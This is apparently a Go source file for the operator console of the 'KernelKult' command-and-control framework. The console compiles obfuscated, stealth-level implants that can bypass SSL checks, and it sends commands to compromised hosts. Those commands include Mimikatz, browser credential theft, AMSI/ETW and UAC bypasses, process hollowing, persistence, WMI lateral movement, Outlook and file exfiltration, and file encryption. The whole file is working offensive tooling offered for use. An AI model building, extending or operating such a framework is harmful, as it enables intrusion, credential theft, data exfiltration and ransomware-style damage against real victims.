package cli

import (
	"encoding/json"
	"fmt"
	"log"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"

	"github.com/chzyer/readline"
)

// --- Mode Constants ---
const (
	ModeMain  = "main"
	ModeBuild = "build"
	ModeC2    = "c2"
	ModeAgent = "agent"
)

// --- Build Configuration ---
type BuildConfig struct {
	Target     string
	Tunnel     string
	Encryption string
	Key        string
	Output     string
	Stealth    string
	AgentToken string // Fix #1: must match KK_AGENT_TOKEN on C2 server
	Lab        bool   // Fix #5: enables SSL bypass feature in agent
}

func NewBuildConfig() *BuildConfig {
	return &BuildConfig{
		Target:     "linux",
		Encryption: "aes",
		Key:        "",
		Output:     "agent",
		Stealth:    "1", // Task #28: Default to standalone obfuscated
		AgentToken: "",
		Lab:        true, // Default to lab mode for UX
	}
}

// --- Console holds all shared state ---
type Console struct {
	rl          *readline.Instance
	projectRoot string

	mode        string
	activeAgent string
	buildCfg    *BuildConfig

	c2Port int
	c2Mode *C2Mode

	waiting    bool
	spinnerIdx int
}

func (c *Console) SetInitialPort(p int) {
	c.c2Port = p
}

// NewConsole creates the unified dashboard.
func NewConsole(projectRoot string) *Console {
	c := &Console{
		projectRoot: projectRoot,
		mode:        ModeMain,
		buildCfg:    NewBuildConfig(),
		c2Port:      5000,
	}
	c.c2Mode = NewC2Mode(c)
	return c
}

func (c *Console) Cleanup() {
	c.c2Mode.StopAll()
}

// Run starts the console loop.
func (c *Console) Run() {
	var err error
	c.rl, err = readline.NewEx(&readline.Config{
		Prompt:          "Kernel@main ~ ",
		HistoryFile:     "/tmp/kernelkult_history",
		InterruptPrompt: "^C",
		EOFPrompt:       "exit",
	})
	if err != nil {
		log.Fatalf("[!] Failed to initialize console: %v", err)
	}
	defer c.rl.Close()
	defer c.Cleanup()

	c.printBanner()
	go c.pullShellOutput()

	for {
		line, err := c.rl.Readline()
		if err != nil {
			break
		}
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}

		switch c.mode {
		case ModeMain:
			if c.handleMain(line) {
				return
			}
		case ModeBuild:
			c.handleBuild(line)
		case ModeC2:
			c.c2Mode.HandleCommand(line)
		case ModeAgent:
			c.handleAgent(line)
		}
	}
}

func (c *Console) printBanner() {
	fmt.Println(`
  +--------------------------------------------------+
  |         KERNELKULT C2 FRAMEWORK v2.0              |
  |         Architecture: Go + Rust                   |
  |         designed by ash7x                         |
  +--------------------------------------------------+
  [*] Type 'help' for available commands.`)
}

func (c *Console) setMode(mode string) {
	c.mode = mode
	switch mode {
	case ModeMain:
		c.rl.SetPrompt("Kernel@main ~ ")
	case ModeBuild:
		c.rl.SetPrompt("Kernel@build ~ ")
	case ModeC2:
		c.rl.SetPrompt("Kernel@c2 ~ ")
	case ModeAgent:
		c.rl.SetPrompt(fmt.Sprintf("Kernel@agent%s $ ", c.activeAgent))
	}
}

// ========================================================
// MODE: MAIN
// ========================================================

func (c *Console) handleMain(line string) bool {
	parts := strings.Fields(line)
	cmd := parts[0]

	switch {
	case line == "help" || line == "?":
		fmt.Println(`
  COMMAND          DESCRIPTION
  -------          -----------
  enter build      Switch to build mode (agent configuration & compilation)
  enter c2         Switch to C2 mode (agent management & operations)
  exit             Exit the KernelKult console
  help             Show this help message`)

	case line == "enter build":
		fmt.Println("[*] Entering build mode...")
		c.setMode(ModeBuild)

	case line == "enter c2":
		fmt.Println("[*] Entering C2 mode...")
		c.setMode(ModeC2)

	case cmd == "exit" || cmd == "quit":
		fmt.Println("[*] Shutting down...")
		c.Cleanup()
		fmt.Println("Goodbye.")
		return true

	default:
		fmt.Printf("[-] Unknown command: %s. Type 'help' for usage.\n", line)
	}
	return false
}

// ========================================================
// MODE: BUILD
// ========================================================

func (c *Console) handleBuild(line string) {
	parts := strings.Fields(line)
	if len(parts) == 0 {
		return
	}
	cmd := parts[0]

	switch {
	case line == "help" || line == "?":
		fmt.Println(`
  COMMAND                            DESCRIPTION
  -------                            -----------
  set target <windows|linux|macos>   Set target platform
  set tunnel <url>                   Set C2 URL (tunnel endpoint)
  set token <agent_token>            Set agent auth token (from C2 log / KK_AGENT_TOKEN)
  set encryption <xor|aes>           Set encryption method
  set key <string>                   Set encryption key (hex, auto-generated if empty)
  set output <filename>              Set output binary name
  set stealth <0-4>                  Set multi-layer stealth level (Windows only)
  set lab <on|off>                   Enable/disable SSL bypass (for ngrok/self-signed certs)
  show config                        Display current build configuration
  build                              Compile agent with current config
  back                               Return to main mode
  help                               Show this help message`)

	case cmd == "set":
		if len(parts) < 3 {
			fmt.Printf("[-] Usage: set <key> <value>\n[*] Hint: Type 'show config' to see current values.\n")
		} else {
			c.buildSet(parts[1], strings.Join(parts[2:], " "))
		}

	case line == "show config":
		c.buildShowConfig()

	case line == "build":
		c.buildAgent()

	case cmd == "back":
		fmt.Println("[*] Returning to main mode.")
		c.setMode(ModeMain)

	default:
		fmt.Printf("[-] Unknown build command: %s\n", line)
	}
}

func (c *Console) buildSet(key, value string) {
	switch key {
	case "target":
		if value != "windows" && value != "linux" && value != "macos" {
			fmt.Println("[-] Valid targets: windows, linux, macos")
			return
		}
		c.buildCfg.Target = value
		fmt.Printf("[+] Target set to: %s\n", value)
	case "tunnel":
		c.buildCfg.Tunnel = value
		fmt.Printf("[+] Tunnel set to: %s\n", value)
	case "token":
		// Fix #1: operator sets the agent token manually, or it auto-reads from c2.log
		c.buildCfg.AgentToken = value
		fmt.Printf("[+] Agent token set.\n")
	case "encryption":
		if value != "aes" && value != "xor" {
			fmt.Println("[-] Valid encryption modes: aes, xor")
			return
		}
		c.buildCfg.Encryption = value
		fmt.Printf("[+] Encryption set to: %s\n", value)
	case "key":
		if value == "" {
			c.buildCfg.Key = ""
			fmt.Println("[+] Key cleared. It will be auto-generated at build time.")
			return
		}
		// Validation: Must be 64-char hex
		v := strings.TrimSpace(value)
		isHex := true
		if len(v) != 64 {
			isHex = false
		} else {
			for _, r := range v {
				if !((r >= '0' && r <= '9') || (r >= 'a' && r <= 'f') || (r >= 'A' && r <= 'F')) {
					isHex = false
					break
				}
			}
		}

		if !isHex {
			fmt.Printf("[-] Invalid key: \"%s\"\n", v)
			fmt.Println("    Key must be exactly 64 hex characters (32 bytes).")
			fmt.Println("    Leave it empty to auto-generate a secure random key.")
			return
		}
		c.buildCfg.Key = strings.ToLower(v)
		fmt.Printf("[+] Key set.\n")
	case "output":
		c.buildCfg.Output = value
		fmt.Printf("[+] Output set to: %s\n", value)
	case "stealth":
		c.buildCfg.Stealth = value
		fmt.Printf("[+] Stealth level set to: %s\n", value)
	case "lab":
		// Fix #5: enable SSL bypass feature for lab/tunnel environments
		if value == "on" || value == "true" || value == "1" {
			c.buildCfg.Lab = true
			fmt.Println("[+] Lab mode ENABLED (SSL cert bypass active in agent).")
		} else {
			c.buildCfg.Lab = false
			fmt.Println("[+] Lab mode DISABLED (SSL validation enforced in agent).")
		}
	default:
		fmt.Printf("[-] Unknown setting: %s\n", key)
	}
}

func (c *Console) buildShowConfig() {
	ext := ""
	switch c.buildCfg.Target {
	case "windows":
		ext = ".exe"
	}

	keyDisplay := c.buildCfg.Key
	if keyDisplay == "" {
		keyDisplay = "(auto-generated at build time)"
	}

	tokenDisplay := c.buildCfg.AgentToken
	if tokenDisplay == "" {
		tokenDisplay = "(auto-read from c2.log at build time)"
	} else if c.c2Mode != nil && c.c2Mode.httpSrv != nil {
		tokenDisplay = tokenDisplay[:8] + "... (auto-filled from active session)"
	} else {
		tokenDisplay = tokenDisplay[:8] + "..."
	}

	fmt.Printf(`
  Build Configuration:
  --------------------
  Target:      %s
  Tunnel:      %s
  Token:       %s
  Encryption:  %s
  Key:         %s
  Stealth:     %s
  Lab Mode:    %v
  Output:      %s%s
`, c.buildCfg.Target, c.buildCfg.Tunnel, tokenDisplay, c.buildCfg.Encryption, keyDisplay, c.buildCfg.Stealth, c.buildCfg.Lab, c.buildCfg.Output, ext)
}

func (c *Console) buildAgent() {
	if c.buildCfg.Tunnel == "" {
		fmt.Println("[-] Tunnel URL is required. Use: set tunnel <url>")
		return
	}

	// Fix #1: Resolve agent token — use manually set token, then try c2.log, then env var
	agentToken := c.buildCfg.AgentToken
	if agentToken == "" && c.c2Mode != nil && c.c2Mode.operatorToken != "" {
		// Task #17: Auto-discovery from in-process server
		// We can't directly access private operatorToken easily if it was private,
		// but since it's in the same package we can, or better, we set it in c.buildCfg.AgentToken in mode_c2.go
		agentToken = c.buildCfg.AgentToken
	}
	if agentToken == "" {
		agentToken = parseAgentTokenFromLog("c2.log")
	}
	if agentToken == "" {
		agentToken = os.Getenv("KK_AGENT_TOKEN")
	}
	if agentToken == "" {
		fmt.Println("[-] Agent token is required.")
		fmt.Println("[*] Options:")
		fmt.Println("    1. Run 'start c2' first, then run 'build' — token auto-read from c2.log")
		fmt.Println("    2. Set manually: set token <token_from_c2_log>")
		fmt.Println("    3. Set env var: export KK_AGENT_TOKEN=<token>")
		return
	}

	builderDir := filepath.Join(c.projectRoot, "builder")

	fmt.Printf("[*] Launching Stealth Builder for target: %s...\n", c.buildCfg.Target)

	args := []string{"run", "--release", "--manifest-path", filepath.Join(builderDir, "Cargo.toml"), "--",
		"--c2-url", c.buildCfg.Tunnel,
		"--target", c.buildCfg.Target,
		"--agent-token", agentToken, // Fix #1: pass agent token to builder
		"--encryption", c.buildCfg.Encryption,
		"--output", c.buildCfg.Output,
	}

	if c.buildCfg.Stealth != "" {
		args = append(args, "--stealth-level", c.buildCfg.Stealth)
	} else {
		args = append(args, "--stealth-level", "0")
	}

	if c.buildCfg.Key != "" {
		args = append(args, "--key", c.buildCfg.Key)
	}

	// Fix #5: Pass --lab to builder when lab mode is enabled
	if c.buildCfg.Lab {
		args = append(args, "--lab")
		fmt.Println("[*] Lab mode: SSL cert bypass enabled in agent.")
	}

	buildCmd := exec.Command("cargo", args...)
	buildCmd.Dir = builderDir
	buildCmd.Stdout = os.Stdout
	buildCmd.Stderr = os.Stderr

	buildErr := buildCmd.Run()

	if buildErr != nil {
		fmt.Println("[-] Build failed. Check the logs above.")
		return
	}

	fmt.Println("[+] Build process completed via builder.")
}

// parseAgentTokenFromLog reads the agent token printed to c2.log at server startup.
func parseAgentTokenFromLog(logPath string) string {
	data, err := os.ReadFile(logPath)
	if err != nil {
		return ""
	}
	prefix := "Agent Token    (KK_AGENT_TOKEN):    "
	for _, line := range strings.Split(string(data), "\n") {
		if strings.Contains(line, prefix) {
			parts := strings.SplitN(line, prefix, 2)
			if len(parts) == 2 {
				tok := strings.TrimSpace(parts[1])
				if len(tok) == 64 {
					return tok
				}
			}
		}
	}
	return ""
}

// ========================================================
// MODE: AGENT
// ========================================================

func (c *Console) handleAgent(line string) {
	parts := strings.Fields(line)
	if len(parts) == 0 {
		return
	}
	cmd := parts[0]

	switch {
	case line == "help" || line == "?":
		fmt.Println(`
  back                                 Return to C2 mode
  mimikatz <command>                   Execute Mimikatz command
  token <list|impersonate|run>         Token manipulation module
  bypass <amsi|etw|all>                Evasion/Patching module
  wmi exec <targ> <user> <pass> <cmd>  WMI lateral movement
  browser <all|chrome|firefox>         Browser credential theft
  hollow <pid> <payload>               Process hollowing
  persist <type> <path>                Persistence (winlogon/service)
  recon <applocker|asr|wsc>            Host reconnaissance
  outlook <contacts|emails>            EXfiltrate Outlook data
  screen capture                       Desktop screenshot
  uac                                  Bypass UAC (Fodhelper)
  help                                 Show this help

  All other input is forwarded as a shell command to the agent.`)

	case cmd == "back" || cmd == "exit":
		// Close shell session via authenticated admin push
		c2URL := fmt.Sprintf("http://127.0.0.1:%d/admin/shell/push", c.c2Port)
		c.c2Mode.adminPost(c2URL, map[string]string{
			"agent_id": c.activeAgent,
			"cmd":      "terminate_shell",
		})

		fmt.Println("[*] Returning to C2 mode.")
		c.waiting = false
		c.setMode(ModeC2)

	default:
		// Forward commands to agent
		var finalCmd string
		trimmedLine := strings.TrimSpace(line)
		if trimmedLine == "" {
			return
		}

		parts := strings.Fields(trimmedLine)
		cmdName := parts[0]

		switch cmdName {
		case "exfil":
			path := strings.TrimSpace(strings.TrimPrefix(trimmedLine, "exfil"))
			if path == "" {
				fmt.Println("[!] Usage: exfil <remote_path>")
				return
			}
			fmt.Printf("[*] Executing: Exfiltration of %s\n", path)
			meta, _ := json.Marshal(map[string]interface{}{
				"type": "exfil",
				"args": path,
			})
			finalCmd = string(meta)

		case "upload":
			if len(parts) < 3 {
				fmt.Println("[!] Usage: upload <local> <remote>")
				return
			}
			localSource := parts[1]
			remoteDest := strings.TrimSpace(strings.TrimPrefix(trimmedLine, "upload "+localSource))

			// 1. Stage file in offerings
			filename := filepath.Base(localSource)
			data, err := os.ReadFile(localSource)
			if err != nil {
				fmt.Printf("[!] Failed to read local file: %v\n", err)
				return
			}

			offeringDir := filepath.Join(c.projectRoot, "offerings")
			os.MkdirAll(offeringDir, 0755)
			offeringPath := filepath.Join(offeringDir, filename)

			if err := os.WriteFile(offeringPath, data, 0644); err != nil {
				fmt.Printf("[!] Failed to stage file in offerings: %v\n", err)
				return
			}

			fmt.Printf("[*] Staged %s for download. Notifying agent...\n", filename)

			meta, _ := json.Marshal(map[string]interface{}{
				"type": "upload",
				"args": map[string]string{
					"local":  filename,
					"remote": remoteDest,
				},
			})
			finalCmd = string(meta)

		case "encrypt":
			path := strings.TrimSpace(strings.TrimPrefix(trimmedLine, "encrypt"))
			if path == "" {
				fmt.Println("[!] Usage: encrypt <path>")
				return
			}
			fmt.Printf("[*] Executing: Encryption of %s\n", path)
			meta, _ := json.Marshal(map[string]interface{}{
				"type": "crypt",
				"args": path,
			})
			finalCmd = string(meta)

		case "delete":
			if len(parts) >= 2 && parts[1] == "agent" {
				fmt.Println("[*] Executing: Agent Self-Destruct")
				meta, _ := json.Marshal(map[string]interface{}{
					"type": "delete",
					"args": "",
				})
				finalCmd = string(meta)
			} else {
				finalCmd = line
			}

		case "pivot":
			if len(parts) >= 2 && parts[1] == "check" {
				fmt.Println("[*] Executing: Pivot Subnet Scan")
				meta, _ := json.Marshal(map[string]interface{}{
					"type": "pivot_scan",
					"args": "auto",
				})
				finalCmd = string(meta)
			} else {
				finalCmd = line
			}

		case "mimikatz":
			mimiCmd := strings.TrimSpace(strings.TrimPrefix(trimmedLine, "mimikatz"))
			if mimiCmd == "" {
				fmt.Println("[!] Usage: mimikatz <command>")
				return
			}
			fmt.Printf("[*] Executing: Mimikatz (%s)\n", mimiCmd)
			meta, _ := json.Marshal(map[string]interface{}{
				"type": "mimikatz",
				"args": mimiCmd,
			})
			finalCmd = string(meta)

		case "token", "bypass", "wmi", "browser", "hollow", "persist", "recon", "outlook", "screen", "uac":
			args := strings.TrimSpace(strings.TrimPrefix(trimmedLine, cmdName))

			// Fix #47: Smart Argument Handling for Persistence
			if cmdName == "persist" {
				pArgs := strings.Fields(args)
				if len(pArgs) == 1 && (pArgs[0] == "service" || pArgs[0] == "winlogon") {
					args = args + " C:\\Users\\Public\\kernel_core.exe"
					fmt.Printf("[*] Auto-appending default payload path: %s\n", args)
				}
			}

			fmt.Printf("[*] Ritual Initiated: %s (%s)\n", cmdName, args)
			meta, _ := json.Marshal(map[string]interface{}{
				"type": cmdName,
				"args": args,
			})
			finalCmd = string(meta)

		case "set":
			if len(parts) >= 3 && parts[1] == "pivot" {
				fmt.Printf("[*] Setting lateral pivot target: %s\n", parts[2])
				return
			}
			finalCmd = line

		default:
			finalCmd = line
			// Correction for common Windows mistakes
			if line == "ls" {
				fmt.Println("[!] Tip: Target is Windows. Use 'dir' to list files.")
			} else if line == "cat" || strings.HasPrefix(line, "cat ") {
				fmt.Println("[!] Tip: Target is Windows. Use 'type' to view files.")
			} else if line == "ip config" {
				finalCmd = "ipconfig"
				fmt.Println("[*] Auto-correcting 'ip config' to 'ipconfig'...")
			}
		}

		c.waiting = true // Always wait for activity after sending
		c2URL := fmt.Sprintf("http://127.0.0.1:%d/admin/shell/push", c.c2Port)
		// Fix #1: use authenticated adminPost for operator shell push
		c.c2Mode.adminPost(c2URL, map[string]string{
			"agent_id": c.activeAgent,
			"cmd":      finalCmd,
		})
	}
}

func (c *Console) pullShellOutput() {
	spinnerFrames := []string{"⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"}

	for {
		if c.mode != ModeAgent || c.activeAgent == "" {
			time.Sleep(500 * time.Millisecond)
			continue
		}

		// Handle spinner if waiting
		if c.waiting {
			c.spinnerIdx = (c.spinnerIdx + 1) % len(spinnerFrames)
			msg := "Waiting cmd response..."
			if c.mode == ModeAgent && c.activeAgent != "" {
				// We haven't received any output yet
				msg = "Waiting for agent heartbeat..."
			}
			fmt.Printf("\r\x1b[2K%s [*] %s ", spinnerFrames[c.spinnerIdx], msg)
		}

		pullURL := fmt.Sprintf("http://127.0.0.1:%d/admin/shell/pull?agent=%s", c.c2Port, c.activeAgent)
		// Fix #1: use authenticated adminGet for shell output poll
		resp, err := c.c2Mode.adminGet(pullURL)
		if err == nil && resp.StatusCode == 200 {
			var result struct {
				Output []string `json:"output"`
			}
			if err := json.NewDecoder(resp.Body).Decode(&result); err == nil && len(result.Output) > 0 {
				c.waiting = false      // Found output, stop spinner
				fmt.Print("\r\x1b[2K") // Clear the entire current line
				for _, out := range result.Output {
					fmt.Print(out)
				}
				c.rl.Refresh() // Redraw the prompt and existing input
			}
			resp.Body.Close()
		}

		if c.waiting {
			time.Sleep(150 * time.Millisecond) // Faster spin-loop
		} else {
			time.Sleep(400 * time.Millisecond) // Normal poll
		}
	}
}

// queueCommand interacts with the db directly because the console and C2 server
// both have access to SQLite with WAL enabled.
func (c *Console) queueCommand(cmdType, args string) {
	if c.c2Mode.db != nil {
		id, err := c.c2Mode.db.QueueCommand(c.activeAgent, cmdType, args)
		if err != nil {
			fmt.Printf("[!] Failed to queue command: %v\n", err)
		} else {
			fmt.Printf("[+] Command queued (ID: %d): %s %s\n", id, cmdType, args)
		}
	} else {
		fmt.Println("[-] C2 Server DB disconnected.")
	}
}
